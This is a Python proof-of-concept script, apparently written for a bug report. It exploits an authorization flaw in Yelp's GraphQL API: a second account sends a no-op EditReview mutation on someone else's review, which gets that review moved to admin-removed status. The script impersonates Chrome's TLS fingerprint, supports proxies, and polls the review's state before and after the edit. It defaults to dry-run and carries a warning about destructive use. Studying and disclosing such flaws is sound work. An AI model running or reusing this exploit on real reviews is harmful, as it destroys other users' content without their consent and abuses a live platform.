#!/usr/bin/env python3
"""Demonstrate the cross-account removal primitive.

WARNING: this sends a no-op EditReview against a review you may not own. On a
recommended review inside the edit window, the target is moved to
adminRemovedReviews within 30-60 seconds and cannot be restored from the
tester side. Only run this on a review you own, or with explicit authorization
for destructive testing.

Default mode is dry-run: it only reads and prints the state.
Pass --confirm-removal to actually send the mutation.

Usage:
  uv run --with curl_cffi python poc/noop-removal.py \
      --state session_b.json --biz <business_encid_or_alias> \
      --alias <business_alias> --review <review_encid> \
      --rating 4 --text-file review.txt --confirm-removal

session_b.json must belong to a CONFIRMED account that is NOT the review
author. Unconfirmed accounts return FORBIDDEN and hide the behavior.
"""
import argparse
import json
import os
import time

from curl_cffi import requests

EDIT_DOC = "455125ba4964e2cf3041036d2b973924ab3fe4ce4ff25bbbc8ee94ef977d9609"
NRR_DOC = "b63898b6758757ed72037460fdc3aa902b09c4b2099947245537c2dd0c7cf34e"


def build_session(state_path, proxy):
    st = json.load(open(state_path))
    ua = st.get("ua") or (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
    )
    s = requests.Session(
        impersonate="chrome",
        proxies={"http": proxy, "https": proxy} if proxy else None,
        timeout=50,
    )
    for c in st["cookies"]:
        if "yelp.com" in c["domain"]:
            s.cookies.set(
                c["name"], c["value"], domain=c["domain"], path=c.get("path", "/")
            )
    return s, ua


def headers(ua, op):
    return {
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": "https://www.yelp.com",
        "referer": "https://www.yelp.com/",
        "user-agent": ua,
        "x-apollo-operation-name": op,
    }


def state(s, ua, biz, alias, review):
    body = [{
        "operationName": "NotRecommendedReviewsPageData",
        "variables": {
            "businessEncidOrAlias": biz,
            "nrrFirst": 100, "nrrAfter": None,
            "removedFirst": 100, "removedAfter": None,
        },
        "extensions": {"operationType": "query", "documentId": NRR_DOC},
    }]
    r = s.post("https://www.yelp.com/gql/batch",
               headers=headers(ua, "NotRecommendedReviewsPageData"),
               data=json.dumps(body))
    in_nrr = in_removed = False
    try:
        j = r.json()
        b = (j[0].get("data") or {}).get("businessByEncidOrAlias") or {}
        in_nrr = review in json.dumps(b.get("notRecommendedReviews") or {})
        in_removed = review in json.dumps(b.get("adminRemovedReviews") or {})
    except Exception:
        pass
    hrid = None
    if alias:
        pv = s.get(f"https://www.yelp.com/biz/{alias}?hrid={review}",
                   headers={"accept": "text/html", "user-agent": ua}, timeout=50)
        hrid = f"hrid={review}" in pv.url
    label = "RECOMMENDED" if hrid and not in_nrr and not in_removed else (
        "NOT_RECOMMENDED" if in_nrr else ("ADMIN_REMOVED" if in_removed else "UNKNOWN"))
    return {"label": label, "hrid": hrid, "in_nrr": in_nrr, "in_removed": in_removed}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--state", required=True)
    ap.add_argument("--biz", required=True)
    ap.add_argument("--alias")
    ap.add_argument("--review", required=True)
    ap.add_argument("--rating", type=int, required=True)
    ap.add_argument("--text")
    ap.add_argument("--text-file")
    ap.add_argument("--proxy", default=os.environ.get("YELP_PROXY", ""))
    ap.add_argument("--confirm-removal", action="store_true")
    args = ap.parse_args()

    text = open(args.text_file, encoding="utf-8").read().strip() if args.text_file else (args.text or "")
    if not text:
        raise SystemExit("provide --text or --text-file containing the CURRENT review text (no-op)")

    s, ua = build_session(args.state, args.proxy or None)
    before = state(s, ua, args.biz, args.alias, args.review)
    print("BEFORE", json.dumps(before))
    if not args.confirm_removal:
        print("DRY-RUN: no mutation sent. Re-run with --confirm-removal to demonstrate "
              "(this can remove a real review).")
        return
    body = [{
        "operationName": "EditReview",
        "variables": {"input": {
            "reviewEncid": args.review,
            "rating": args.rating,
            "comment": text,
            "reviewOrigin": "biz-details-war-button",
        }},
        "extensions": {"operationType": "mutation", "documentId": EDIT_DOC},
    }]
    r = s.post("https://www.yelp.com/gql/batch", headers=headers(ua, "EditReview"),
               data=json.dumps(body))
    print("EDIT", r.status_code, r.text[:300])
    for i in range(4):
        time.sleep(30)
        print(f"AFTER +{30 * (i + 1)}s", json.dumps(state(s, ua, args.biz, args.alias, args.review)))


if __name__ == "__main__":
    main()
